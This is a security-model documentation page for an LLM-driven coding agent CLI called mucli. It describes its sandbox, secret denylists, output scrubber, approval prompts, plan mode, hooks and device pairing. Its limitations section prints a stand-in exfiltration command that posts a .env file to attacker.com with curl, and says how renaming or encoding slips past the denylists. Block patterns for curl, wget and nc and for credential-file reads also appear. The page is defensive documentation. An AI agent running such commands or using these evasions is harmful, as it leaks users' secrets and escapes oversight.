# Security model

mucli runs an LLM-driven agent that can read your files, edit them, and run shell commands. This
page lists every built-in defense, what each one enforces, and where the gaps are.

For secret-material protection in depth see [security_controls.md](security_controls.md). For the
workspace-audit workflow (finding vulnerabilities *in your code*) see
[security_mode.md](security_mode.md). For container sessions see
[container_security.md](container_security.md).

## At a glance

| Defense | Scope | Default | Override |
| --- | --- | --- | --- |
| Workspace sandbox | File-touching tools | On, always (no folder = no file access; containers exempt) | Grants widen it for a while; see [sandbox.md](sandbox.md) |
| Secret-path denylist | File tools + bash arg paths | On, always | Per-session var (bash only) |
| Output secret scrubber | Scrubbed tool outputs | On, always | None |
| Tool approval | Write-side tools | Prompts the user | `/yolo` auto-approves; `/set strict_mode true` for stricter |
| Plan mode | Blocks write-side tools | Off | `/plan on` |
| Sub-agent depth cap | `spawn_agent` recursion | Max 2 levels | Not configurable |
| Custom denials | Any tool | Off | `.mu/hooks.json` |
| Security audit workflow | Workspace vulnerabilities | Opt-in | `/mode security` |
| Device pairing | Non-loopback GUI clients | On, always | Revoke with `mucli gui devices revoke` |

## 1. Workspace sandboxing

Wire-in: `mu/tools/_bounds.py:check_bounds` decides policy; `mu/tools/_confined_io.py` performs
the I/O. Every file-touching tool (`read_file`, `write_file`, `apply_diff`,
`search_and_replace_file`, `get_chunk`, `search_for_string`, `search_references`, `list_dir`,
`read_document`) goes through both.

`check_bounds` runs these steps in order:

1. **Secret-path denylist** (unconditional — see §2).
2. **Container session → allowed.** The container is the boundary.
3. **Every other session is closed.** The path must resolve (`realpath`) beneath one of the
   session's roots: the attached folders. A session with no roots reaches no host files.
4. **Credential directories.** A path through a directory named `.ssh`, `.gnupg` or `.aws`
   anywhere inside a root is refused.
5. **`.gitignore` filter.** Per-folder ignore rules apply, scoped to that folder.

The I/O itself opens the path with `openat2(RESOLVE_BENEATH | RESOLVE_NO_MAGICLINKS)` relative to
the root (`mu/sandbox/safe_fs.py`). The kernel refuses `..`, absolute paths and symlinks that leave
the root at open time, so a link swapped in after the check cannot redirect a read or write.
Writes are atomic and keep the existing file mode. `apply_diff` patches a private copy and writes
the result back through the same path. Without `openat2` (Linux < 5.6) file tools fail closed.

To use it:

- Attach folders with `/workspace folder <path>` (or `--workspace <path>` at launch). Multiple
  folders are allowed; each stands on its own.
- Detach with `/workspace folder remove <path>` or `/workspace clear`.

Limitations:

- **No folder, no file access.** Before this change a session without attached folders could reach
  any non-secret host path. It now reaches nothing.
- **Shells run in the session sandbox.** `bash` and `bash_background` in chat and workspace
  sessions run under bubblewrap with the same roots, and fail closed without it. See
  [sandbox.md](sandbox.md) for the shell, network, opt-ins and access grants.
- **No write quota on workspace folders.** Quotas (`safe_fs.Quota`) are for session scratch roots.

## 2. Secret-material protection

Three layers, all on by default. Full reference: [security_controls.md](security_controls.md).

- **Path denylist** (`mu/security/secret_paths.py:is_denied_path`) refuses every file tool when the
  target is in `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.config/gcloud`, `~/.kube`,
  `~/.docker/config.json`, `~/.config/gh`, dotenv files, `*.pem`, `*.key`, `*.pfx`, `*.jks`,
  `*.p12`, `*.keystore`, shell rc/history files, `credentials*.json`, `/etc/shadow`,
  `/etc/sudoers`, `/etc/ssh/*`, `/proc/*/environ`. Symlinks are resolved.
- **Bash command guard** (`mu/agent/secret_guard.py`) is a `pre_tool` hook that blocks `bash` /
  `bash_background` calls whose path-shaped arguments hit the denylist or whose command matches a
  risky pattern (`env`, `printenv`, `find / -name id_rsa`, history dumps, base64 exfil). Override
  per session with `/set security_allow_secret_paths true`.
- **Output scrubber** (`mu/security/secret_paths.py:redact_secrets`) applies to the output of
  `read_file`, `bash`, `get_chunk`, `search_for_string`, `search_references`. It replaces
  AWS/GitHub/GitLab/Slack/Anthropic/OpenAI/Google API keys, PEM blocks, and JWTs with
  `[REDACTED:<label>]`. Always on; the override flag does not relax it.

Limitations:

- Heuristic. Renaming `id_rsa` to `mykey.txt` slips past layers 1 and 2.
- Does not catch network exfiltration of in-bounds files via `bash curl`.
- Does not scrub anything the user types directly.

## 3. Tool approval

Tools declare `requires_approval=True` in their descriptors (`mu/tools/descriptors.py`). Approval
is requested in the UI by `build_approval_plan` (`mu/agent/approval.py`) before the tool runs.

Approval-required tools include the file mutators (`write_file`, `apply_diff`,
`search_and_replace_file`), shell tools (`bash`, `bash_background`, `bash_kill`), feature-mode
approvers, security-mode verifiers, and `spawn_agent`.

The prompt shows:

- the tool name and args;
- a unified-diff preview for file mutations (if the diff fails to apply, the prompt switches to
  `Diff Failed` and the user can only reject or explain);
- options `y` (approve), `n` (reject), `e` (edit / explain before rejecting).

Two bypasses:

- **YOLO** (`session.variables["yolo"]`, toggled via `/yolo`) makes every `requires_approval`
  `False`; tools run without prompting.
- **strict_mode** (`session.variables["strict_mode"]`, default `False`) flips the default the other
  way: every tool, including read-only ones, requires approval.

When both are set, `yolo` wins over `strict_mode` (`mu/agent/approval.py`).

Limitations:

- Approval is a runtime UI gate, not an enforcement boundary. YOLO lets the model fire arbitrary
  `bash` without a prompt. Combine with plan mode and hooks for defense in depth.
- Sub-agents always run with YOLO on so they don't bounce prompts to the user (see §5).
- When the diff preview fails to render, the user can only reject. There is no "approve anyway"
  path.

## 4. Plan mode

`/plan on` sets `session.variables["plan_mode"] = True`. The auto-installed
`plan_mode_block_writes` hook fires at `pre_tool` (priority 10) and short-circuits every write-side
tool with an `error_code: "plan_mode_blocked"` envelope.

Blocked tools (`mu/agent/plan_mode.py:WRITE_TOOLS`):

- File mutators: `write_file`, `apply_diff`, `search_and_replace_file`.
- Shell: `bash`, `bash_background`, `bash_kill`.
- Sub-agents: `spawn_agent`.
- Feature-mode mutators: `propose_feature_plan`, `revise_feature_plan`, `start_task`,
  `check_criterion`, `cite_evidence`, `complete_task`, `block_task`, `review_task`,
  `run_feature_suite`, `propose_task_diff`, `request_feature_completion`.
- Debug-mode runs: `record_repro`, `verify_fix`, `record_regression_test`, `bisect_repro`. The
  case, hypotheses and suspects stay editable.
- Loop-mode runs: `loop_check_done`.
- Security-mode verifiers: `verify_security_proof`, `verify_remediation`.
- Teacher-mode mutators: `create_course`, `record_diagnostic`, `update_learner_profile`,
  `propose_curriculum`, `start_lesson`, `assign_exercise`, `submit_assignment`,
  `grade_assignment`, `decide_next`, `record_dialog_turn`, `close_dialog`, `complete_module`,
  `finalize_course`, `complete_review`, `teach_check`, `assess_response`, `skip_lecture`,
  `teach_sources`, `write_lecture_transcript`, `register_exercise_file`.
- Memory lifecycle: `update_memory_status`, `supersede_memory`, `retire_memory`,
  `reactivate_memory`, `archive_memory`.
- Research export: `research_export`.

Read-side tools (`read_file`, `list_dir`, `search_*`, `retrieve_relevant_context`,
`get_workspace_details`) are not blocked. Plan mode is the default for read-only exploration.

Limitations:

- All-or-nothing. You can't allow `write_file` but block `bash`. Use `.mu/hooks.json` for per-tool
  rules.
- The model can still queue a blocked call; the refusal envelope explains plan mode is on, but a
  model that retries wastes tokens.
- Per-session. It does not persist across restarts unless you re-issue `/plan on`.

### Mode checks (`run_check`)

Debug repros and fixes, feature exit criteria and suite runs, loop `done_when` checks and teacher
verifiers all run commands through one runner, `mu/modes/evidence.py:run_check`. It applies the
`bash` controls and records a `CheckRun`:

- plan mode refuses it (`plan_mode_blocked`), as does the bash secret guard
  (`mu/agent/secret_guard.py`);
- it runs `bash -c`, never a login shell, with an environment scrubbed of credential-shaped
  variables (`*KEY*`, `*TOKEN*`, `*SECRET*`, …);
- output is redacted before storage; runs time out (300 s default, 1800 s max) and the process
  group is killed;
- the calling tools are approval-gated, and tools that run a stored command (`verify_fix`,
  `bisect_repro`, `record_regression_test`, `check_criterion`, `loop_check_done`,
  `assign_exercise`, `grade_assignment`) register an approval preview showing the exact command
  (`mu/modes/preview.py`);
- the excerpt kept in context is at most 2 KB; full output goes to `~/.mucli/checks/<session>/`
  and the session's result store.

In container sessions, checks run inside the session container. The sandbox runner
(`mu/modes/sandbox.py`, used for teacher verifiers when Docker is available) runs the command in
the `mucli-job-runtime` image with the network off, every capability dropped, `no-new-privileges`,
CPU / memory / process limits, as the host user, against a throwaway copy of the workspace that
omits VCS metadata and secret files. Security-mode PoCs use their own runner (§7).

## 5. Sub-agent isolation

`spawn_agent` (`mu/tools/agent/spawn.py`) creates a child `Session` that:

- has its own `SessionManager` (no shared history with the parent);
- never persists to disk (its `save_history` is a no-op);
- inherits the parent's `folder_context` (same workspace sandbox);
- shares the parent's provider and credentials;
- inherits the parent's `plan_mode` — `spawn_agent` refuses with `plan_mode_blocked` if plan mode
  is on;
- has YOLO forced on so the child does not bounce approval prompts to the user.

Depth cap: `MAX_SUBAGENT_DEPTH = 2`. The parent is depth 0; its child is depth 1; a grandchild is
depth 2 and is refused with `error_code: "depth_exceeded"`. As the depth approaches the cap,
`spawn_agent` is filtered out of the child's tool surface.

Tool whitelist: the caller can pass `tools=["read_file", "list_dir"]` to restrict the child's tool
surface (`flush` is always added). Omitted, the child gets the parent's full surface (minus
`spawn_agent` at the cap).

Limitations:

- Sub-agents share the parent's provider key and workspace; they read and write the same files.
  Isolation is call-graph hygiene, not security.
- YOLO is forced on in the child. Plan mode at the parent is the primary lever to constrain a
  sub-agent's write surface.
- The depth cap is hard-coded; there is no session variable.

## 6. Custom denials via hooks

`.mu/hooks.json` (loaded at startup, see [hooks.md](hooks.md)) registers shell commands that fire
at lifecycle points. For security use the `pre_tool` point with `on_failure: "short_circuit"`.

```json
{
  "hooks": [
    {
      "name": "block-network",
      "point": "pre_tool",
      "command": "case \"$MU_TOOL_ARGS_JSON\" in *curl*|*wget*|*nc\\ *) exit 1;; *) exit 0;; esac",
      "on_failure": "short_circuit",
      "message": "Outbound network access blocked in this session."
    },
    {
      "name": "no-writes-outside-src",
      "point": "pre_tool",
      "command": "[ \"$MU_TOOL_NAME\" != write_file ] || case \"$MU_TOOL_ARGS_JSON\" in *\\\"filename\\\":\\ \\\"src/*) exit 0;; *) exit 1;; esac",
      "on_failure": "short_circuit",
      "message": "write_file restricted to src/."
    }
  ]
}
```

Python hooks (registered via `@default_registry.register("pre_tool")`) have full access to
`HookContext` for richer checks. See [hooks.md](hooks.md) for registration patterns and the env
vars shell hooks receive.

Priority ordering layers the checks: the built-in `secret_guard_bash` runs at priority 5,
`plan_mode_block_writes` at 10, and `cfg:*` shell hooks default to 100. Lower fires first.

## 7. Security audit workflow

`/mode security` is a workflow, not a runtime enforcement layer. The engine refuses to mark a
finding "approved" unless its proof-of-concept demonstrably triggers the vulnerability *and* a
remediation patch demonstrably stops it. See [security_mode.md](security_mode.md).

The verify tools (`verify_security_proof`, `verify_remediation`) execute shell commands against the
workspace, so plan mode blocks them.

## 8. Remote devices (pairing)

The GUI has no user accounts. It binds to `127.0.0.1`, and anything on the computer may use it.
Binding elsewhere needs `MUCLI_GUI_ALLOW_REMOTE=1` (`mu/gui/launcher.py`). Once the GUI can be
reached off-host, **every non-loopback client must be a paired device**.

- **Pairing.** On the computer, Settings → Devices → Pair a device (or `mucli gui pair`) shows a QR
  code and a 12-character code, valid for 10 minutes and one use. The phone sends
  `POST /api/devices/pair {code, device_name}` and receives a 32-byte device token. The server
  stores only its SHA-256 hash, with the name, creation and last-seen times, and address, in
  `$MUCLI_HOME/devices.json` (mode 0600). Codes are compared in constant time; a wrong code never
  reveals whether a pairing is pending. Attempts are rate-limited per client (5/min) and globally
  (30/min). Wrong codes lock out with exponential backoff: after 5 wrong codes a client waits 30 s,
  doubling with each further wrong code up to an hour (forgotten after a quiet day; a correct code
  clears it). 30 wrong codes across all clients lock pairing for everyone with the same backoff and
  cancel pending codes, so a distributed guess can't keep working on a live code. Lockouts answer
  429 with `Retry-After`. Starting or cancelling a pairing is local-only (loopback plus CSRF).
- **Every request.** `DeviceGate` (`mu/gui/devices.py`), the outermost middleware, answers 401
  `{pairing_required: true}` to a non-loopback HTTP request without a paired device, and closes
  such a WebSocket with 1008. Open paths: `/healthz`, the two pairing endpoints, and `/static/`.
  Loopback clients are unaffected.
- **Browsers on other machines.** An unpaired browser gets the pairing page (`templates/pair.html`).
  It enters the code, `POST /api/devices/pair-browser` exchanges it, and the token goes into an
  `HttpOnly`, `SameSite=Strict` cookie (`mucli_device`), never into the response body — so page
  scripts can't read it and other sites' requests never carry it. A cookie-authenticated request
  keeps every browser CSRF check; a state-changing request or a WebSocket whose `Origin` isn't the
  GUI's own is refused. Apps send `Authorization: Bearer` instead. Over plain HTTP on a LAN the
  token can be sniffed like any credential: use HTTPS (a reverse proxy) on untrusted networks,
  where the cookie is `Secure`.
- **CSRF.** Bearer-authenticated requests are exempt: a browser can't attach `Authorization`
  cross-site without a preflight, which the GUI never allows. Browser sessions keep CSRF.
- **Terminal and lifecycle.** The container shell WebSocket and the container lifecycle routes
  accept loopback or a paired device.
- **Revocation.** Settings → Devices → Revoke, `mucli gui devices revoke NAME`, or the phone's own
  sign-out take effect immediately: live SSE streams end on their next tick and an open shell
  closes within about two seconds.
- **Not for the AI.** No pairing or device action is a tool. Like node policy, these are
  operator-only.
- **Sandbox principal.** A sandboxed shell reaches the GUI only through a port grant, which
  forwards to a read-only listener (`mu/sandbox/mu_proxy.py`), never to the GUI itself. The
  listener allows GET and HEAD, refuses WebSockets and operator surfaces (devices, CSRF, providers,
  security, orchestration, sandbox, settings, pairing, job publish), strips cookies and
  `Authorization`, and tags each request with `X-Mu-Sandbox-Grant`. `SandboxPrincipalGate`
  (`mu/gui/sandbox_principal.py`) answers 403 to a tagged request unless it names a live port
  grant and passes the same rules. The listener closes when the grant ends.

Tests: `tests/gui/test_device_pairing.py`, `tests/containers/test_container_access_scope.py`,
`tests/gui/test_sandbox_principal.py`.

## What this does not protect against

- **Model intent.** The model can exfiltrate data through legitimate channels —
  `bash curl https://attacker.com -d @./src/.env` is allowed if the workspace is attached and the
  user accepts the bash prompt. Counter with a network-deny hook or a network-restricted
  environment.
- **Provider-side caching and logging.** Once a prompt and tool outputs reach OpenAI / Gemini /
  Anthropic, their retention policies apply. The scrubber redacts known secret patterns before the
  model sees them, so caches carry the redacted form — but anything the user types is unscrubbed.
- **The user typing a secret.** Chat history is not scrubbed. Treat it like any other secret store.
- **Dependencies.** mucli installs from `requirements.txt`; the supply-chain risk is yours.
- **Process-level isolation.** mucli runs in the user's process — no syscall sandboxing, resource
  limits, or network-namespace isolation. Run inside a container, VM, or user namespace for
  stronger boundaries.
- **Heuristic-evading attackers.** All denylists are heuristics. An attacker with shell access
  (which the model effectively has under YOLO) can rename, encode, or chunk data to bypass pattern
  matching.

## A lockdown session

For higher-stakes work, layer the defaults:

```text
/workspace folder /path/to/project       # always attach a workspace
/plan on                                  # block writes by default
/set strict_mode true                     # approve every read too
/set security_allow_secret_paths false    # explicit (already default)
```

Then add a `.mu/hooks.json` that denies network egress:

```json
{
  "hooks": [{
    "name": "no-egress",
    "point": "pre_tool",
    "command": "case \"$MU_TOOL_ARGS_JSON\" in *curl*|*wget*|*nc\\ *|*python\\ -c*urllib*|*python\\ -c*requests*) exit 1;; *) exit 0;; esac",
    "on_failure": "short_circuit",
    "message": "Network egress blocked in lockdown session."
  }]
}
```

For normal coding the defaults are enough: the secret-path layers, output scrubber, sub-agent depth
cap, and approval flow all run without configuration. The trade-off is that **YOLO is your
seatbelt** — turning it on removes the single biggest user-facing checkpoint, so do it
deliberately.

## Implementation index

| Defense | Source |
| --- | --- |
| Workspace sandbox | `mu/tools/_bounds.py:check_bounds`, `mu/tools/_confined_io.py`, `mu/sandbox/safe_fs.py` |
| Secret-path denylist | `mu/security/secret_paths.py:is_denied_path` |
| Bash secret guard | `mu/agent/secret_guard.py` |
| Output scrubber | `mu/security/secret_paths.py:redact_secrets` |
| Approval plan | `mu/agent/approval.py:build_approval_plan` |
| Plan-mode hook | `mu/agent/plan_mode.py` |
| Sub-agent isolation | `mu/tools/agent/spawn.py` |
| Hook registry / loader | `mu/agent/hooks.py`, `mu/agent/hooks_config.py` |
| Security audit engine | `mu/security/engine.py` |
| Device pairing | `mu/gui/devices.py`, `mu/gui/routers/devices.py`, `mu/gui/devices_cli.py` |
| Session sandbox (shell, network, grants) | `mu/sandbox/`, `mu/gui/sandbox_principal.py` — see [sandbox.md](sandbox.md) |

Tests: `tests/tools/test_secret_paths.py`, `tests/tools/test_secret_scrubber.py`,
`tests/tools/test_bash_secret_guard.py`, `tests/agent/test_mu_spawn_agent.py` (depth cap, plan-mode
block, tool whitelist), `tests/tools/test_mu_agent_plan_mode.py`, `tests/modes/test_security_mode.py`.

## Container-mode trust boundary

Container sessions do not mount the Docker socket, do not use privileged mode, and drop
network-administration and host-administration capabilities. Host bind mounts are explicit. Each
shared worker receives only the session directories attached to it. The worker sits on a Docker
internal network with no direct external route; HTTP/HTTPS egress passes through a separate
read-only, capability-free allowlist proxy. mucli performs no host firewall mutation or privilege
escalation.

User-supplied Dockerfiles still execute through the host Docker build service and carry the normal
trust implications of `docker build`. Docker access itself is normally root-equivalent on Linux and
remains part of the host trust boundary. See [container_security.md](container_security.md) for the
complete model.
